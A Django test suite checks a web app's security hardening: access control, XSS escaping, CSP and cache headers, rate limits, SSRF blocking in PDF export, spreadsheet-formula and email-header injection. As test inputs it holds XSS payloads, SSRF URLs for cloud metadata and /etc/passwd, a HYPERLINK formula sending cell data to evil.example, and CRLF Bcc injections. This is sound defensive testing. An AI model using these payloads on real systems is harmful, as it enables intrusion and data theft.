from unittest.mock import patch

from django.test import RequestFactory, SimpleTestCase
from django.urls import reverse

from insitu.tests import base
from insitu.views.protected import AllowAny, ProtectedView

XSS = '<img src=x onerror="alert(1)">'
XSS_ESCAPED = "&lt;img src=x onerror=&quot;alert(1)&quot;&gt;"


class ProtectedViewDefaultTest(base.FormCheckTestCase):
    """A view that forgets its permission_classes is not public."""

    class NoPermissions(ProtectedView):
        def get(self, request):
            from django.http import HttpResponse

            return HttpResponse("secret")

    class Public(ProtectedView):
        permission_classes = (AllowAny,)

        def get(self, request):
            from django.http import HttpResponse

            return HttpResponse("public")

    def test_no_permission_classes_denies(self):
        request = RequestFactory().get("/")
        request.user = self.creator
        with self.assertLogs("insitu.views.protected.views", "ERROR"):
            resp = self.NoPermissions.as_view()(request)
        self.assertEqual(resp.status_code, 403)

    def test_allow_any(self):
        from django.contrib.auth.models import AnonymousUser

        request = RequestFactory().get("/")
        request.user = AnonymousUser()
        resp = self.Public.as_view()(request)
        self.assertEqual(resp.status_code, 200)


class ExportLogsTest(base.FormCheckTestCase):
    def setUp(self):
        super().setUp()
        self.url = reverse("export_logs")
        self.params = {
            "start_date": "2000-01-01",
            "end_date": "2100-01-01",
            "requested_user": self.creator.username,
        }

    def test_anonymous_forbidden(self):
        resp = self.client.get(self.url, self.params)
        self.assertNotEqual(resp.status_code, 200)
        self.assertNotIn("spreadsheet", resp.get("Content-Type", ""))

    def test_logged_in(self):
        self.client.force_login(self.creator)
        resp = self.client.get(self.url, self.params)
        self.assertEqual(resp.status_code, 200)

    def test_missing_and_invalid_dates(self):
        self.client.force_login(self.creator)
        resp = self.client.get(self.url, {"requested_user": self.creator.username})
        self.assertEqual(resp.status_code, 200)
        resp = self.client.get(self.url, {"start_date": "not-a-date"})
        self.assertEqual(resp.status_code, 400)

    def test_change_name_email_anonymous(self):
        resp = self.client.post(reverse("change_name_email"), {"first_name": "x"})
        self.assertNotEqual(resp.status_code, 302)


class ListJsonEscapingTest(base.FormCheckTestCase):
    """DataTables inserts the cells as HTML: user-entered values are escaped,
    the links to the detail pages are kept."""

    def test_product_name_escaped(self):
        product = base.ProductFactory(name=XSS, acronym=XSS)
        data = self.client.get(reverse("product:json")).json()
        row = next(r for r in data["data"] if str(r[0]) == str(product.pk))
        cells = " ".join(str(c) for c in row)
        self.assertNotIn("<img", cells)
        self.assertIn(XSS_ESCAPED, cells)
        url = reverse("product:detail", kwargs={"pk": product.pk})
        self.assertIn(f'<a href="{url}">', cells)

    def test_provider_cells_escaped(self):
        provider = base.DataProviderFactory(
            name=XSS, native_name=XSS, created_by=self.creator
        )
        base.DataProviderDetailsFactory(
            data_provider=provider, email=XSS, phone=XSS, created_by=self.creator
        )
        data = self.client.get(reverse("provider:json")).json()
        row = next(r for r in data["data"] if str(r[0]) == str(provider.pk))
        cells = " ".join(str(c) for c in row)
        self.assertNotIn("<img", cells)
        self.assertIn(XSS_ESCAPED, cells)
        url = reverse("provider:detail", kwargs={"pk": provider.pk})
        self.assertIn(f"<a href='{url}'>", cells)
        # booleans stay booleans (the JS renders them as icons)
        self.assertTrue(any(isinstance(c, bool) for c in row), row)


class MarkdownxStaffOnlyTest(base.FormCheckTestCase):
    def test_anonymous_and_non_staff(self):
        for user in (None, self.creator):
            if user:
                self.client.force_login(user)
            for name in ("markdownx_upload", "markdownx_markdownify"):
                resp = self.client.post(reverse(name), {"content": "# x"})
                self.assertEqual(resp.status_code, 302, name)  # to the admin login

    def test_staff(self):
        self.client.force_login(base.UserFactory(username="Staff", is_staff=True))
        resp = self.client.post(reverse("markdownx_markdownify"), {"content": "# x"})
        self.assertEqual(resp.status_code, 200)
        self.assertIn(b"<h1>x</h1>", resp.content)


class PivotPDFTest(base.FormCheckTestCase):
    url = "/reports/report/pdf/"
    table = "<table class='pvtTable'><tr><th>Name</th></tr><tr><td>1</td></tr></table>"

    def test_anonymous_can_export(self):
        resp = self.client.post(self.url, {"data": self.table, "title": "T"})
        self.assertEqual(resp.status_code, 200)
        self.assertEqual(resp["Content-Type"], "application/pdf")
        self.assertTrue(resp.content.startswith(b"%PDF"))

    def test_no_network_or_file_access(self):
        import socket
        from unittest.mock import patch

        html = (
            self.table
            + '<img src="http://169.254.169.254/latest/meta-data/">'
            + '<img src="http://example.com/x.png">'
            + '<img src="file:///etc/passwd">'
            + '<link rel="stylesheet" href="http://internal-service:8080/admin">'
        )
        with patch.object(
            socket, "create_connection", side_effect=AssertionError("network")
        ) as conn, patch.object(
            socket, "getaddrinfo", side_effect=AssertionError("dns")
        ) as dns:
            resp = self.client.post(self.url, {"data": html})
        conn.assert_not_called()
        dns.assert_not_called()
        self.assertNotIn(b"root:", resp.content)

    def test_error_does_not_echo_html(self):
        from unittest.mock import patch

        with patch("insitu.views.reports.pisa.CreatePDF", side_effect=ValueError):
            resp = self.client.post(self.url, {"data": "<script>x</script>"})
        self.assertEqual(resp.status_code, 400)
        self.assertNotIn(b"<script>", resp.content)


class ContentSecurityPolicyTest(base.FormCheckTestCase):
    def test_header(self):
        resp = self.client.get(reverse("about"))
        policy = resp["Content-Security-Policy"]
        directives = dict(
            (d.strip().split(" ", 1) + [""])[:2]
            for d in policy.split(";")
            if d.strip()
        )
        script_src = directives["script-src"]
        self.assertIn("'nonce-", script_src)
        self.assertNotIn("'unsafe-inline'", script_src)
        self.assertNotIn("'unsafe-eval'", script_src)
        # no CDN: the libraries are in our static files
        for host in ("cdnjs.cloudflare.com", "code.jquery.com"):
            self.assertNotIn(host, policy)
        self.assertEqual(directives["object-src"], "'none'")
        self.assertEqual(directives["default-src"], "'self'")
        # the inline scripts of the page carry this request's nonce
        nonce = script_src.split("'nonce-")[1].split("'")[0]
        self.assertIn(f'nonce="{nonce}"', resp.content.decode())


class SecurityHeadersTest(base.FormCheckTestCase):
    def test_csrf_token_in_page_not_in_scripts_cookie(self):
        resp = self.client.get(reverse("about"))
        self.assertTrue(resp.cookies["csrftoken"]["httponly"])
        self.assertIn('<meta name="csrf-token" content="', resp.content.decode())

    def test_pages_not_stored(self):
        resp = self.client.get(reverse("about"))
        self.assertEqual(resp["Cache-Control"], "no-store")
        self.assertIn("camera=()", resp["Permissions-Policy"])

    def test_view_cache_control_kept(self):
        # django-datatables-view sets its own (never cache) header
        self.login_creator()
        resp = self.client.get(reverse("data:json"))
        self.assertIn("max-age=0", resp["Cache-Control"])


class LoginRateLimitTest(base.FormCheckTestCase):
    def setUp(self):
        super().setUp()
        from django.core.cache import caches

        caches["ratelimit"].clear()
        self.user = base.UserFactory(username="limited")
        self.user.set_password("right-password")
        self.user.save()

    def login(self, password):
        return self.client.post(
            reverse("auth:login"), {"username": "limited", "password": password}
        )

    def test_locked_after_failures(self):
        from django.test import override_settings

        with override_settings(LOGIN_FAILURES_LIMIT=3):
            for _ in range(3):
                self.assertEqual(self.login("wrong").status_code, 200)
            resp = self.login("right-password")
        self.assertEqual(resp.status_code, 200)  # the form again, not logged in
        self.assertContains(resp, "Too many failed login attempts")
        self.assertNotIn("_auth_user_id", self.client.session)

    def test_success_resets_counter(self):
        from django.test import override_settings

        with override_settings(LOGIN_FAILURES_LIMIT=3):
            self.login("wrong")
            self.login("wrong")
            self.assertEqual(self.login("right-password").status_code, 302)
            self.client.logout()
            self.login("wrong")
            self.login("wrong")
            self.assertEqual(self.login("right-password").status_code, 302)


class PasswordResetRateLimitTest(base.FormCheckTestCase):
    def test_emails_limited(self):
        from django.core import mail
        from django.core.cache import caches
        from django.test import override_settings

        caches["ratelimit"].clear()
        base.UserFactory(username="resetme", email="reset@example.com")
        with override_settings(PASSWORD_RESET_REQUESTS_LIMIT=2):
            for _ in range(4):
                resp = self.client.post(
                    reverse("password_reset"), {"email": "reset@example.com"}
                )
                self.assertEqual(resp.status_code, 302)  # same answer every time
        self.assertEqual(len(mail.outbox), 2)


class PasswordResetEmailTest(base.FormCheckTestCase):
    def test_cis2_text_with_working_link(self):
        from django.core import mail
        from django.core.cache import caches

        caches["ratelimit"].clear()
        base.UserFactory(username="resetme", email="reset@example.com")
        self.client.post(reverse("password_reset"), {"email": "reset@example.com"})
        self.assertEqual(len(mail.outbox), 1)
        body = mail.outbox[0].body
        self.assertIn("resetme CIS2 Account", body)
        link = next(line for line in body.splitlines() if "://" in line)
        path = link.split("://", 1)[1].split("/", 1)[1]
        resp = self.client.get("/" + path, follow=True)
        self.assertEqual(resp.status_code, 200)
        self.assertIn("new_password1", resp.content.decode())


class ApiTokenTest(base.FormCheckTestCase):
    url = "/provider/list/json/"

    def get(self, token):
        return self.client.get(self.url, HTTP_AUTHORIZATION=f"Token {token}")

    def test_token(self):
        from unittest.mock import patch

        with patch("insitu.views.protected.permissions.API_TOKEN", "s3cret"):
            self.assertEqual(self.get("s3cret").status_code, 200)
            self.assertNotEqual(self.get("wrong").status_code, 200)
            self.assertNotEqual(self.get("").status_code, 200)

    def test_closed_without_configured_token(self):
        from unittest.mock import patch

        with patch("insitu.views.protected.permissions.API_TOKEN", ""):
            self.assertNotEqual(self.get("").status_code, 200)


class SettingsTest(base.FormCheckTestCase):
    def run_settings(self, env):
        import os
        import subprocess
        import sys

        code = "import copernicus.settings as s; print(s.SESSION_COOKIE_SECURE)"
        clean = {
            k: v for k, v in os.environ.items() if k not in ("SECRET_KEY", "DEBUG")
        }
        return subprocess.run(
            [sys.executable, "-c", code],
            env={**clean, "ALLOWED_HOSTS": "localhost", **env},
            capture_output=True,
            text=True,
        )

    def test_secret_key_required_without_debug(self):
        result = self.run_settings({})
        self.assertNotEqual(result.returncode, 0)
        self.assertIn("SECRET_KEY must be set", result.stderr)

    def test_secure_cookies_by_default(self):
        result = self.run_settings({"SECRET_KEY": "x"})
        self.assertEqual(result.stdout.strip(), "True", result.stderr)

    def test_debug_without_secret_key(self):
        result = self.run_settings({"DEBUG": "1"})
        self.assertEqual(result.stdout.strip(), "False", result.stderr)


class SearchEscapingTest(base.FormCheckTestCase):
    def test_like_wildcards_are_literal(self):
        base.ProductFactory(name="Test product")
        for text in ("%", "_", "Test%product"):
            resp = self.client.get(reverse("product:json"), {"search[value]": text})
            self.assertEqual(resp.status_code, 200)
            self.assertEqual(resp.json()["recordsFiltered"], 0, text)

    def test_query_syntax_is_not_applied(self):
        base.ProductFactory(name="Test product")
        base.ProductFactory(name="Other product")
        # a regular expression matching everything, outside the phrase
        resp = self.client.get(
            reverse("product:json"), {"search[value]": 'zzz" OR name:/.*/ OR "'}
        )
        self.assertEqual(resp.status_code, 200)
        self.assertEqual(resp.json()["recordsFiltered"], 0)


class ExcelFormulaTest(base.FormCheckTestCase):
    FORMULA = '=HYPERLINK("https://evil.example/?"&A1,"x")'

    def assert_text_cells(self, content):
        from io import BytesIO

        from openpyxl import load_workbook

        wb = load_workbook(BytesIO(content))
        cells = [c for ws in wb for row in ws.iter_rows() for c in row]
        found = [c for c in cells if c.value == self.FORMULA]
        self.assertTrue(found, "the value is missing from the file")
        for cell in found:
            self.assertEqual(cell.data_type, "s")

    def test_explorer_exporter(self):
        from explorer.models import Query

        query = Query.objects.create(
            title="F",
            sql=f"SELECT '{self.FORMULA.replace(chr(39), chr(39) * 2)}' AS v",
        )
        self.client.force_login(self.creator)
        resp = self.client.get(
            reverse("reports:download", kwargs={"query_id": query.pk}),
            {"format": "excel"},
        )
        self.assertEqual(resp.status_code, 200)
        self.assert_text_cells(resp.content)

    def test_logs_export(self):
        from insitu.models import LoggedAction

        from django.utils import timezone

        LoggedAction.objects.create(
            logged_date=timezone.now(),
            user=self.creator.username,
            action="x",
            target_type="x",
            target_note=self.FORMULA,
        )
        self.client.force_login(self.creator)
        resp = self.client.get(
            reverse("export_logs"),
            {
                "start_date": "2000-01-01",
                "end_date": "2100-01-01",
                "requested_user": self.creator.username,
            },
        )
        self.assert_text_cells(resp.content)

    def test_products_export(self):
        base.ProductFactory(name=self.FORMULA)
        self.client.force_login(base.UserFactory(username="su", is_superuser=True))
        resp = self.client.get(reverse("product:export"))
        self.assertEqual(resp.status_code, 200)
        self.assert_text_cells(resp.content)


class AboutPageSanitizingTest(base.FormCheckTestCase):
    def test_release_and_changelog(self):
        from insitu.models import ChangeLog, Release

        Release.objects.create(
            version="1",
            current=True,
            description='# Title\n\n<script>alert(1)</script><img src=x onerror="alert(2)">',
        )
        ChangeLog.objects.create(
            version="1",
            current=True,
            description='<b>bold</b><script>alert(3)</script><a href="javascript:alert(4)">x</a>',
        )
        self.client.force_login(self.creator)  # the changelog is for users
        html = self.client.get(reverse("about")).content.decode()
        self.assertIn("<h1>Title</h1>", html)
        self.assertIn("<b>bold</b>", html)
        for bad in ("alert(1)", "onerror", "alert(3)", "javascript:"):
            self.assertNotIn(bad, html)


class LogoutAndDocsTest(base.FormCheckTestCase):
    def test_nav_logs_out_with_post(self):
        self.client.force_login(self.creator)
        html = self.client.get(reverse("about")).content.decode()
        self.assertIn(f'<form method="POST" action="{reverse("auth:logout")}"', html)
        self.assertNotIn(f'<a href="{reverse("auth:logout")}"', html)

    def test_user_guide_is_public(self):
        resp = self.client.get(reverse("user_manual"))
        self.assertEqual(resp.status_code, 200)


class SentryUserTest(base.FormCheckTestCase):
    def test_no_email(self):
        from unittest.mock import patch

        from django.test import override_settings

        self.client.force_login(self.creator)
        with override_settings(SENTRY_DSN="https://k@sentry.example/1"), patch(
            "insitu.middleware.sentry_sdk.set_user"
        ) as set_user:
            self.client.get(reverse("about"))
        set_user.assert_called_once_with(
            {"id": self.creator.id, "username": self.creator.username}
        )


class NoShellAtImportTest(SimpleTestCase):
    """Production does not allow starting a shell. django-cryptography (SQL
    explorer) declares a development version, for which Django runs `git log`
    through /bin/sh: that must not happen."""

    def test_development_version_starts_no_process(self):
        import django.utils.version as version

        cache_clear = getattr(version.get_git_changeset, "cache_clear", None)
        if cache_clear:
            cache_clear()  # Django caches the result: really run it again
        with patch("subprocess.run", side_effect=PermissionError("no shell")), patch(
            "subprocess.Popen", side_effect=PermissionError("no shell")
        ):
            self.assertEqual(version.get_version((2, 2, 0, "alpha", 0)), "2.2")


class MailHelpersTest(SimpleTestCase):
    def test_header_value_is_single_line(self):
        from insitu.mail import header_value

        value = header_value("name\r\nBcc: evil@example.com\x00")
        self.assertNotIn("\n", value)
        self.assertNotIn("\r", value)
        self.assertEqual(value, "name Bcc: evil@example.com")

    def test_recipients(self):
        from insitu.mail import clean_recipients

        with self.assertLogs("insitu.mail", "WARNING"):
            recipients = clean_recipients(
                [
                    "a@example.com",
                    "a@example.com",
                    "",
                    None,
                    "b@example.com\r\nBcc: evil@example.com",
                    "not-an-email",
                ]
            )
        self.assertEqual(recipients, ["a@example.com"])

    def test_feedback(self):
        from insitu.mail import FEEDBACK_MAX_LENGTH, clean_feedback

        self.assertEqual(clean_feedback(" line 1\r\nline 2\x07 "), "line 1\nline 2")
        self.assertEqual(len(clean_feedback("x" * 20000)), FEEDBACK_MAX_LENGTH)


class RequestChangesMailTest(base.FormCheckTestCase):
    def test_object_name_cannot_inject_headers(self):
        from django.core import mail

        self.creator.email = "creator@example.com"
        self.creator.save()
        data = base.DataFactory(
            name="Data\r\nBcc: evil@example.com", created_by=self.creator
        )
        data.state = "ready"
        data.save()
        self.client.force_login(self.other_user)
        resp = self.client.post(
            reverse(
                "data:transition",
                kwargs={
                    "source": "ready",
                    "target": "changes",
                    "transition": "request_changes",
                    "pk": data.pk,
                },
            ),
            {"feedback": "please fix\x07 this\r\n"},
        )
        self.assertEqual(resp.status_code, 302)
        self.assertEqual(len(mail.outbox), 1)
        message = mail.outbox[0]
        self.assertNotIn("\n", message.subject)
        self.assertEqual(message.bcc, [])
        self.assertEqual(message.to, [self.creator.email])
        data.refresh_from_db()
        self.assertEqual(data.feedback, "please fix this")


class NoHiddenInputsTest(base.FormCheckTestCase):
    def test_delete_confirmation_is_the_submit_button(self):
        data = base.DataFactory(created_by=self.creator)
        self.login_creator()
        page = self.client.get(reverse("data:delete", kwargs={"pk": data.pk}))
        html = page.content.decode()
        self.assertNotIn('name="confirm" value="1"/>', html)
        self.assertIn(
            '<button class="btn btn-danger" type="submit" name="confirm" value="1">',
            html,
        )
        self.client.post(
            reverse("data:delete", kwargs={"pk": data.pk}), {"confirm": "1"}
        )
        data.refresh_from_db()
        self.assertTrue(data._deleted)

    def test_product_requirement_edit_ignores_posted_keys(self):
        metrics = base.RequirementFactory.create_metrics(self.creator)
        requirement = base.RequirementFactory(created_by=self.creator, **metrics)
        rel = base.ProductRequirementFactory(
            requirement=requirement, created_by=self.creator
        )
        other_product = base.ProductFactory()
        other_requirement = base.RequirementFactory(created_by=self.creator, **metrics)
        url = reverse(
            "requirement:product:edit",
            kwargs={"requirement_pk": requirement.pk, "pk": rel.pk},
        )
        self.login_creator()
        page = self.client.get(url).content.decode()
        self.assertNotIn('type="hidden" name="product"', page)
        self.assertNotIn('type="hidden" name="requirement"', page)
        resp = self.client.post(
            url,
            {
                "product": other_product.pk,
                "requirement": other_requirement.pk,
                "note": "changed",
                "level_of_definition": rel.level_of_definition.pk,
                "relevance": rel.relevance.pk,
                "criticality": rel.criticality.pk,
                "barriers": [b.pk for b in rel.barriers.all()]
                or [base.BarrierFactory().pk],
            },
        )
        self.assertEqual(resp.status_code, 302)
        rel.refresh_from_db()
        self.assertEqual(rel.note, "changed")
        self.assertEqual(rel.product_id, rel.product.pk)
        self.assertNotEqual(rel.product_id, other_product.pk)
        self.assertEqual(rel.requirement_id, requirement.pk)
